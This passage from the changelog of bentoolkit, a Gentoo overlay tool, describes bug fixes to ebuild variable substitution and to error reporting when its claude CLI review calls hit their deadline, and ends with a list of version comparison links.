  durations are recorded too, and the cost of a review is now recoverable from
  a run's own output instead of by instrumenting again.

### Fixed
- **The auxiliary variable substitution can no longer bleed past the assignment
  it means.** `regexp.QuoteMeta` pins the variable's name but not its position,
  so the unanchored pattern also matched a longer name merely ending in the
  target one, and a commented-out assignment — and `ReplaceAllString` rewrote
  every match. A single bump could corrupt three lines it had no business
  touching.

  This is the `aux_var` half of the lesson `substituteCommitHash` already
  learned when an unanchored match clobbered a vendored revision; the two were
  asymmetric, and only one of them was anchored. Latent rather than live: all
  six ebuilds declaring `aux_var` put the assignment at column zero with no
  colliding name in the file, so this is a guard against the next ebuild.

- **An auxiliary variable that already holds the right value no longer fails the
  bump.** `substituteAuxVar` decided on difference: when the rewritten ebuild
  came out equal to the original it reported the variable as absent. But
  "nothing changed" has two causes and only one of them is a fault, so a bump
  died naming a variable that was sitting right there in the file, leaving the
  staged tree behind.

  Reachable whenever an upstream keeps the auxiliary value across two releases.
  `net-misc/nxplayer` shipped 10.0.59 and 10.0.60 both as build `_1`, so there
  was nothing to substitute and the apply aborted. Every package declaring
  `aux_var` was exposed to the same stall. Presence decides now, which is what
  the sibling `substituteCommitHash` has done since it met the same conflation
  on a pure base correction: absence is the error, a no-op is a successful
  nothing.

- **Neither review wrapper blames the ebuilds any more.** `overlay compare`'s
  divergence and realignment reviewers both wrapped every failure as `the claude
  CLI could not read the two ebuilds`. Neither seam opens a file: both ebuilds
  arrive as bytes, read upstream, and all the wrapper does is put them on the
  CLI's stdin — so the sentence was false for every failure it could ever
  report, on both paths. Each now names its own review and lets the classified
  cause through unaltered. The one place that still says the ebuilds could not
  be read is the one where that is what happened.

- **A `claude` invocation killed by its own deadline now says so.** Every failed
  review of `overlay compare --realign` was reported as `the claude CLI could
  not read the two ebuilds: ... claude CLI failed: signal: killed`. Reading the
  ebuilds was never what failed. `run` in `claude_code.go` never read its own
  context, so a SIGKILL from this program's 120-second budget arrived
  indistinguishable from any other spawn failure, and the message sent whoever
  debugged it to the filesystem.

  The context is now read before anything frames the failure, and the three
  outcomes get three sentences: an elapsed deadline names the budget actually in
  force, a process that never started says that, and a process that ran and
  exited keeps the exit-code framing it always had. A run ended by a parent
  rather than by this client's own budget claims no number — quoting one would
  assert that a value ran out when it had not.

- **One precedence, consulted once, instead of two that could drift.** The
  ordering that decides which of the three failures happened — a context error
  outranks any exit-code framing — was written only inside `formatFixerError` in
  `manifest_fixer.go`. It is now a classifier that both the fixers and the
  review path consume. What is shared is the order and nothing else: the four
  existing fixer messages are byte for byte what they were, because a review
  told "claude fixer aborted" would be told about an operation it never ran.

[Unreleased]: https://github.com/obentoo/bentoolkit/compare/v0.74.0...HEAD
[0.74.0]: https://github.com/obentoo/bentoolkit/compare/v0.73.1...v0.74.0
[0.73.1]: https://github.com/obentoo/bentoolkit/compare/v0.73.0...v0.73.1
[0.73.0]: https://github.com/obentoo/bentoolkit/compare/v0.72.0...v0.73.0
[0.72.0]: https://github.com/obentoo/bentoolkit/compare/v0.71.0...v0.72.0
[0.71.0]: https://github.com/obentoo/bentoolkit/compare/v0.70.0...v0.71.0
[0.70.0]: https://github.com/obentoo/bentoolkit/compare/v0.69.0...v0.70.0
[0.69.0]: https://github.com/obentoo/bentoolkit/compare/v0.68.0...v0.69.0
[0.68.0]: https://github.com/obentoo/bentoolkit/compare/v0.67.0...v0.68.0
[0.67.0]: https://github.com/obentoo/bentoolkit/compare/v0.66.0...v0.67.0
[0.66.0]: https://github.com/obentoo/bentoolkit/compare/v0.65.0...v0.66.0
[0.65.0]: https://github.com/obentoo/bentoolkit/compare/v0.64.1...v0.65.0
[0.64.1]: https://github.com/obentoo/bentoolkit/compare/v0.64.0...v0.64.1
[0.64.0]: https://github.com/obentoo/bentoolkit/compare/v0.63.0...v0.64.0
[0.63.0]: https://github.com/obentoo/bentoolkit/compare/v0.62.1...v0.63.0
[0.62.1]: https://github.com/obentoo/bentoolkit/compare/v0.62.0...v0.62.1
[0.62.0]: https://github.com/obentoo/bentoolkit/compare/v0.61.0...v0.62.0
[0.61.0]: https://github.com/obentoo/bentoolkit/compare/v0.60.1...v0.61.0
[0.60.1]: https://github.com/obentoo/bentoolkit/compare/v0.60.0...v0.60.1
[0.60.0]: https://github.com/obentoo/bentoolkit/compare/v0.59.0...v0.60.0
[0.59.0]: https://github.com/obentoo/bentoolkit/compare/v0.58.0...v0.59.0
[0.58.0]: https://github.com/obentoo/bentoolkit/compare/v0.57.0...v0.58.0
[0.57.0]: https://github.com/obentoo/bentoolkit/compare/v0.56.4...v0.57.0
[0.56.4]: https://github.com/obentoo/bentoolkit/compare/v0.56.3...v0.56.4
[0.56.3]: https://github.com/obentoo/bentoolkit/compare/v0.56.2...v0.56.3
[0.56.2]: https://github.com/obentoo/bentoolkit/compare/v0.56.1...v0.56.2
[0.56.1]: https://github.com/obentoo/bentoolkit/compare/v0.56.0...v0.56.1
[0.56.0]: https://github.com/obentoo/bentoolkit/compare/v0.55.0...v0.56.0
[0.55.0]: https://github.com/obentoo/bentoolkit/compare/v0.54.0...v0.55.0
[0.54.0]: https://github.com/obentoo/bentoolkit/compare/v0.53.0...v0.54.0
[0.53.0]: https://github.com/obentoo/bentoolkit/compare/v0.52.0...v0.53.0
[0.52.0]: https://github.com/obentoo/bentoolkit/compare/v0.51.0...v0.52.0
[0.51.0]: https://github.com/obentoo/bentoolkit/compare/v0.50.3...v0.51.0
[0.50.3]: https://github.com/obentoo/bentoolkit/compare/v0.50.2...v0.50.3
[0.50.2]: https://github.com/obentoo/bentoolkit/compare/v0.50.1...v0.50.2
[0.50.1]: https://github.com/obentoo/bentoolkit/compare/v0.50.0...v0.50.1
[0.50.0]: https://github.com/obentoo/bentoolkit/compare/v0.49.3...v0.50.0
[0.49.3]: https://github.com/obentoo/bentoolkit/compare/v0.49.2...v0.49.3
[0.49.2]: https://github.com/obentoo/bentoolkit/compare/v0.49.1...v0.49.2
[0.49.1]: https://github.com/obentoo/bentoolkit/compare/v0.49.0...v0.49.1
[0.49.0]: https://github.com/obentoo/bentoolkit/compare/v0.48.0...v0.49.0
[0.48.0]: https://github.com/obentoo/bentoolkit/compare/v0.47.0...v0.48.0
[0.47.0]: https://github.com/obentoo/bentoolkit/compare/v0.46.3...v0.47.0
[0.46.3]: https://github.com/obentoo/bentoolkit/compare/v0.46.2...v0.46.3
[0.46.2]: https://github.com/obentoo/bentoolkit/compare/v0.46.1...v0.46.2
[0.46.1]: https://github.com/obentoo/bentoolkit/compare/v0.46.0...v0.46.1
[0.46.0]: https://github.com/obentoo/bentoolkit/compare/v0.45.0...v0.46.0
[0.45.0]: https://github.com/obentoo/bentoolkit/compare/v0.44.1...v0.45.0
[0.44.1]: https://github.com/obentoo/bentoolkit/compare/v0.44.0...v0.44.1
[0.44.0]: https://github.com/obentoo/bentoolkit/compare/v0.43.0...v0.44.0
[0.43.0]: https://github.com/obentoo/bentoolkit/compare/v0.42.2...v0.43.0
[0.42.2]: https://github.com/obentoo/bentoolkit/compare/v0.42.1...v0.42.2
[0.42.1]: https://github.com/obentoo/bentoolkit/compare/v0.42.0...v0.42.1
[0.42.0]: https://github.com/obentoo/bentoolkit/compare/v0.41.2...v0.42.0
[0.41.2]: https://github.com/obentoo/bentoolkit/compare/v0.41.1...v0.41.2
[0.41.1]: https://github.com/obentoo/bentoolkit/compare/v0.41.0...v0.41.1
[0.41.0]: https://github.com/obentoo/bentoolkit/compare/v0.40.2...v0.41.0
[0.40.2]: https://github.com/obentoo/bentoolkit/compare/v0.40.1...v0.40.2
[0.40.1]: https://github.com/obentoo/bentoolkit/compare/v0.40.0...v0.40.1
[0.40.0]: https://github.com/obentoo/bentoolkit/compare/v0.39.0...v0.40.0
[0.39.0]: https://github.com/obentoo/bentoolkit/compare/v0.38.0...v0.39.0
[0.38.0]: https://github.com/obentoo/bentoolkit/compare/v0.37.4...v0.38.0
[0.37.4]: https://github.com/obentoo/bentoolkit/compare/v0.37.3...v0.37.4
[0.37.3]: https://github.com/obentoo/bentoolkit/compare/v0.37.2...v0.37.3
[0.37.2]: https://github.com/obentoo/bentoolkit/compare/v0.37.1...v0.37.2
[0.37.1]: https://github.com/obentoo/bentoolkit/compare/v0.37.0...v0.37.1
[0.37.0]: https://github.com/obentoo/bentoolkit/compare/v0.36.0...v0.37.0
[0.36.0]: https://github.com/obentoo/bentoolkit/compare/v0.35.0...v0.36.0
[0.35.0]: https://github.com/obentoo/bentoolkit/compare/v0.34.0...v0.35.0
[0.34.0]: https://github.com/obentoo/bentoolkit/compare/v0.33.3...v0.34.0
[0.33.3]: https://github.com/obentoo/bentoolkit/compare/v0.33.2...v0.33.3
[0.33.2]: https://github.com/obentoo/bentoolkit/compare/v0.33.1...v0.33.2
[0.33.1]: https://github.com/obentoo/bentoolkit/compare/v0.33.0...v0.33.1
[0.33.0]: https://github.com/obentoo/bentoolkit/compare/v0.32.0...v0.33.0
[0.32.0]: https://github.com/obentoo/bentoolkit/compare/v0.31.1...v0.32.0
[0.31.1]: https://github.com/obentoo/bentoolkit/compare/v0.31.0...v0.31.1
[0.31.0]: https://github.com/obentoo/bentoolkit/compare/v0.30.3...v0.31.0
[0.30.3]: https://github.com/obentoo/bentoolkit/compare/v0.30.2...v0.30.3
[0.30.2]: https://github.com/obentoo/bentoolkit/compare/v0.30.1...v0.30.2
[0.30.1]: https://github.com/obentoo/bentoolkit/compare/v0.30.0...v0.30.1
[0.30.0]: https://github.com/obentoo/bentoolkit/compare/v0.29.1...v0.30.0
